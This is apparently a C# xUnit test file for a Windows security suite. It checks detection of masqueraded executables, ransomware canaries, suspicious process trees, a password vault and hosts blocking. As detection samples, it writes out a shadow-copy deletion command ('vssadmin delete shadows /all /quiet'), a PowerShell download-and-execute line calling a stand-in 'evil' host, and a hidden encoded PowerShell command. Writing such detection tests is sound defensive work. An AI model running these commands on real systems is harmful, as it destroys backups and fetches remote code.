using System.Security.Cryptography;
using AegisGuard.Core.Abstractions;
using AegisGuard.Core.Models;
using AegisGuard.Core.Services;
using Xunit;

namespace AegisGuard.Core.Tests;

public sealed class SecurityEngineTests
{
    private sealed class FakeShellRunner : IShellRunner
    {
        public bool IsWindows => false;
        public bool IsElevated => true;
        public Task<ShellResult> RunPowerShellAsync(string script, TimeSpan? timeout = null, CancellationToken ct = default) =>
            Task.FromResult(new ShellResult(0, string.Empty, string.Empty));
        public Task<ShellResult> RunProcessAsync(string fileName, string arguments, TimeSpan? timeout = null, CancellationToken ct = default) =>
            Task.FromResult(new ShellResult(0, string.Empty, string.Empty));
    }

    [Fact]
    public async Task ReconCoreEngine_DetectsEicarQuarantinesEncryptsAndRestores()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"recon_core_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);
        try
        {
            var store = new JsonIncidentStore(tempRoot);
            using var engine = new AegisCoreEngine(store);

            var detection = await engine.RunSafeEngineTestAsync();

            Assert.Equal(RiskLevel.Critical, detection.Severity);
            Assert.True(detection.IsQuarantined);
            Assert.False(File.Exists(detection.FilePath));

            var vaultItems = engine.GetQuarantinedItems();
            Assert.Single(vaultItems);
            Assert.True(File.Exists(vaultItems[0].VaultFilePath));

            // Restore from AES-256-GCM vault and verify file returns intact
            var restoreRes = await engine.RestoreQuarantinedItemAsync(vaultItems[0].Id);
            Assert.True(restoreRes.Success);
            Assert.True(File.Exists(detection.FilePath));
            Assert.Empty(engine.GetQuarantinedItems());
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public async Task ReconCoreEngine_DetectsPeMasqueradeAndShadowCopyWiperScript()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"recon_heur_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);
        try
        {
            var store = new JsonIncidentStore(tempRoot);
            using var engine = new AegisCoreEngine(store);

            // 1. PE executable disguised as a .pdf
            var fakePdf = Path.Combine(tempRoot, "quarterly_invoice.pdf");
            var peBytes = new byte[128];
            peBytes[0] = (byte)'M';
            peBytes[1] = (byte)'Z';
            BitConverter.GetBytes(64).CopyTo(peBytes, 60);
            peBytes[64] = (byte)'P';
            peBytes[65] = (byte)'E';
            await File.WriteAllBytesAsync(fakePdf, peBytes);

            var peDetection = await engine.ScanFileAsync(fakePdf);
            Assert.NotNull(peDetection);
            Assert.Equal(RiskLevel.Critical, peDetection.Severity);
            Assert.Contains("MasqueradedExecutable", peDetection.ThreatName);

            // 2. Ransomware shadow-copy wiping batch script
            var wiperBat = Path.Combine(tempRoot, "cleanup.bat");
            await File.WriteAllTextAsync(wiperBat, "@echo off\nvssadmin.exe delete shadows /all /quiet\n");

            var wiperDetection = await engine.ScanFileAsync(wiperBat);
            Assert.NotNull(wiperDetection);
            Assert.Equal(RiskLevel.Critical, wiperDetection.Severity);
            Assert.Contains("ShadowCopyWiper", wiperDetection.ThreatName);

            // 3. Shannon entropy check
            var randomBytes = RandomNumberGenerator.GetBytes(8192);
            var highEntropy = AegisCoreEngine.ComputeShannonEntropy(randomBytes);
            var lowEntropy = AegisCoreEngine.ComputeShannonEntropy("AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"u8);
            Assert.True(highEntropy > 7.5);
            Assert.Equal(0, lowEntropy);
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public void BehavioralGuard_FlagsShadowCopyWiperAndSystemMasquerade()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"recon_behav_{Guid.NewGuid():N}");
        try
        {
            var guard = new BehavioralGuardService(new FakeShellRunner(), new JsonIncidentStore(tempRoot));

            var wiper = guard.AnalyzeProcess(new ProcessThreatInfo
            {
                ProcessId = 4421,
                ProcessName = "cmd.exe",
                ExecutablePath = @"C:\Windows\System32\cmd.exe",
                CommandLine = "cmd.exe /c vssadmin delete shadows /all /quiet"
            });
            Assert.Equal(RiskLevel.Critical, wiper.RiskLevel);

            var fakeSvchost = guard.AnalyzeProcess(new ProcessThreatInfo
            {
                ProcessId = 5112,
                ProcessName = "svchost.exe",
                ExecutablePath = @"C:\Users\Public\svchost.exe",
                CommandLine = @"C:\Users\Public\svchost.exe"
            });
            Assert.Equal(RiskLevel.Critical, fakeSvchost.RiskLevel);

            var realSvchost = guard.AnalyzeProcess(new ProcessThreatInfo
            {
                ProcessId = 800,
                ProcessName = "svchost.exe",
                ExecutablePath = @"C:\Windows\System32\svchost.exe",
                CommandLine = @"C:\Windows\System32\svchost.exe -k netsvcs"
            });
            Assert.Equal(RiskLevel.Clean, realSvchost.RiskLevel);

            // MITRE T1566.001 Parent-Child Spawn: Word spawning PowerShell
            var macroSpawn = guard.AnalyzeProcess(new ProcessThreatInfo
            {
                ProcessId = 6022,
                ParentProcessId = 3100,
                ParentProcessName = "winword.exe",
                ProcessName = "powershell.exe",
                ExecutablePath = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                CommandLine = "powershell.exe -NoProfile"
            });
            Assert.Equal(RiskLevel.Critical, macroSpawn.RiskLevel);
            Assert.Contains("T1566.001", macroSpawn.MitreTechnique);
            Assert.Equal("winword.exe -> powershell.exe", macroSpawn.ProcessTreeDisplay);

            Assert.True(BehavioralGuardService.IsSuspiciousScriptBlock("IEX (New-Object Net.WebClient).DownloadString('http://evil')"));
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public async Task PrivacyImmunization_AppliesAndCleanlyRemovesHostsBlock()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"recon_hosts_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);
        var hostsPath = Path.Combine(tempRoot, "hosts");
        await File.WriteAllTextAsync(hostsPath, "127.0.0.1 localhost\n");

        try
        {
            var service = new PrivacyImmunizationService(new FakeShellRunner(), new JsonIncidentStore(tempRoot), hostsPath);
            var applyRes = await service.ApplyHostsImmunizationAsync();
            Assert.True(applyRes.Success);

            var status = await service.GetStatusAsync();
            Assert.True(status.HostsImmunized);
            Assert.True(status.BlockedDomainCount >= 40);

            var removeRes = await service.RemoveHostsImmunizationAsync();
            Assert.True(removeRes.Success);

            var restoredContent = await File.ReadAllTextAsync(hostsPath);
            Assert.Contains("127.0.0.1 localhost", restoredContent);
            Assert.DoesNotContain("BEGIN AEGISGUARD IMMUNIZATION", restoredContent);
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public async Task SystemTuneUp_ShredsFilePermanently()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"recon_shred_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);
        var secretFile = Path.Combine(tempRoot, "sensitive_document.txt");
        await File.WriteAllTextAsync(secretFile, "TOP SECRET PERSONAL TAX RECORD");

        try
        {
            var tuneUp = new SystemTuneUpService(new FakeShellRunner(), new JsonIncidentStore(tempRoot));
            var res = await tuneUp.ShredFileAsync(secretFile, passes: 3);

            Assert.True(res.Success);
            Assert.False(File.Exists(secretFile));
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public async Task PasswordVault_EncryptsRejectsWrongKeyAndDecryptsWithMasterKey()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"recon_vault_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);
        var vaultPath = Path.Combine(tempRoot, "vault.agv");

        try
        {
            var vault = new PasswordVaultService(new JsonIncidentStore(tempRoot), vaultPath);
            var generated = vault.GenerateStrongPassword(20, includeSymbols: true);
            var (score, _) = vault.EvaluatePasswordStrength(generated);
            Assert.True(score >= 85);

            var createRes = await vault.CreateOrUnlockAsync("SuperSecretMaster!2026");
            Assert.True(createRes.Success);

            var saveRes = await vault.SaveCredentialAsync(new VaultCredential
            {
                SiteName = "Bank Portal",
                Username = "alice@example.com",
                Password = generated
            });
            Assert.True(saveRes.Success);
            vault.Lock();
            Assert.False(vault.IsUnlocked);

            var wrongRes = await vault.CreateOrUnlockAsync("WrongPassword123!");
            Assert.False(wrongRes.Success);

            var unlockRes = await vault.CreateOrUnlockAsync("SuperSecretMaster!2026");
            Assert.True(unlockRes.Success);
            var creds = vault.GetCredentials();
            Assert.Single(creds);
            Assert.Equal(generated, creds[0].Password);
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public void FootholdAnalyzer_FlagsObfuscatedPowerShellAndDoubleExtension()
    {
        var analyzer = new FootholdRiskAnalyzer();
        var ps = analyzer.Analyze(new FootholdItem
        {
            Category = FootholdCategory.ScheduledTask,
            Name = "WindowsTelemetryUpdater",
            Location = "\\",
            CommandLine = @"powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA==",
            IsSigned = false
        });
        Assert.Equal(RiskLevel.Critical, ps.RiskLevel);

        var dbl = analyzer.Analyze(new FootholdItem
        {
            Category = FootholdCategory.RegistryRun,
            Name = "InvoiceViewer",
            Location = @"HKCU:\Software\Microsoft\Windows\CurrentVersion\Run",
            CommandLine = @"C:\Users\Alice\AppData\Local\Temp\invoice.pdf.exe",
            IsSigned = false
        });
        Assert.Equal(RiskLevel.Critical, dbl.RiskLevel);
    }

    [Fact]
    public async Task RansomwareCanaryService_DetectsRealTimeModification()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"recon_canary_{Guid.NewGuid():N}");
        var canaryDir = Path.Combine(tempRoot, "Docs");
        var dataDir = Path.Combine(tempRoot, "Data");
        Directory.CreateDirectory(canaryDir);
        Directory.CreateDirectory(dataDir);

        try
        {
            var store = new JsonIncidentStore(dataDir);
            using var service = new RansomwareCanaryService(new FakeShellRunner(), store);

            var alertTcs = new TaskCompletionSource<CanaryAlert>(TaskCreationOptions.RunContinuationsAsynchronously);
            service.AlertRaised += (_, alert) => alertTcs.TrySetResult(alert);

            var deployed = await service.DeployCanariesAsync([canaryDir]);
            Assert.Single(deployed);

            await File.WriteAllTextAsync(deployed[0].FilePath, "ENCRYPTED_BY_TEST_RANSOMWARE_PAYLOAD");
            var completed = await Task.WhenAny(alertTcs.Task, Task.Delay(TimeSpan.FromSeconds(4)));
            Assert.Same(alertTcs.Task, completed);

            var verified = await service.VerifyIntegrityAsync();
            Assert.Equal(CanaryStatus.Compromised, verified[0].Status);
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public void WingetAndNetworkAndDnsParsers_WorkAccurately()
    {
        const string sampleWinget = """
            Name                        Id                        Version      Available    Source
            --------------------------------------------------------------------------------------
            Google Chrome               Google.Chrome             130.0.6723   131.0.6778   winget
            7-Zip 24.08 (x64)           7zip.7zip                 24.08        24.09        winget
            2 upgrades available.
            """;
        var apps = WingetUpdaterService.ParseWingetUpgradeTable(sampleWinget);
        Assert.Equal(2, apps.Count);

        const string arpSample = """
              192.168.1.1           aa-bb-cc-dd-ee-01     dynamic
              192.168.1.15          11-22-33-44-55-66     dynamic
              192.168.1.255         ff-ff-ff-ff-ff-ff     static
            """;
        var devices = WindowsNetworkInspectorService.ParseArpTable(arpSample, "192.168.1.1");
        Assert.Equal(2, devices.Count);
        Assert.True(devices[0].IsGateway);

        const string cfJson = """{"AdapterName":"Wi-Fi","DnsServers":["1.1.1.2","1.0.0.2"],"NetworkProtectionEnabled":true}""";
        var cfStatus = WindowsDnsShieldService.ParseStatusJson(cfJson);
        Assert.True(cfStatus.IsProtected);
    }

    [Fact]
    public void SecurityPostureCalculator_DropsToCriticalOnCanaryTripOrActiveCoreThreat()
    {
        var calc = new SecurityPostureCalculator();

        var healthy = calc.Calculate(
            coreShieldActive: true,
            activeCoreThreats: 0,
            osShield: null,
            footholds: Array.Empty<FootholdItem>(),
            processes: Array.Empty<ProcessThreatInfo>(),
            canaries: [new CanaryFile { Status = CanaryStatus.Armed }],
            alerts: Array.Empty<CanaryAlert>(),
            canaryMonitoringActive: true,
            immunization: new ImmunizationStatus { HostsImmunized = true },
            dnsStatus: new DnsShieldStatus { IsProtected = true },
            outdatedApps: Array.Empty<OutdatedApp>());

        Assert.Equal(100, healthy.Score);
        Assert.Equal(ProtectionState.Protected, healthy.State);

        var critical = calc.Calculate(
            coreShieldActive: true,
            activeCoreThreats: 2,
            osShield: null,
            footholds: Array.Empty<FootholdItem>(),
            processes: Array.Empty<ProcessThreatInfo>(),
            canaries: [new CanaryFile { Status = CanaryStatus.Armed }],
            alerts: Array.Empty<CanaryAlert>(),
            canaryMonitoringActive: true,
            immunization: new ImmunizationStatus { HostsImmunized = true },
            dnsStatus: new DnsShieldStatus { IsProtected = true },
            outdatedApps: Array.Empty<OutdatedApp>());

        Assert.Equal(ProtectionState.Critical, critical.State);
    }
}
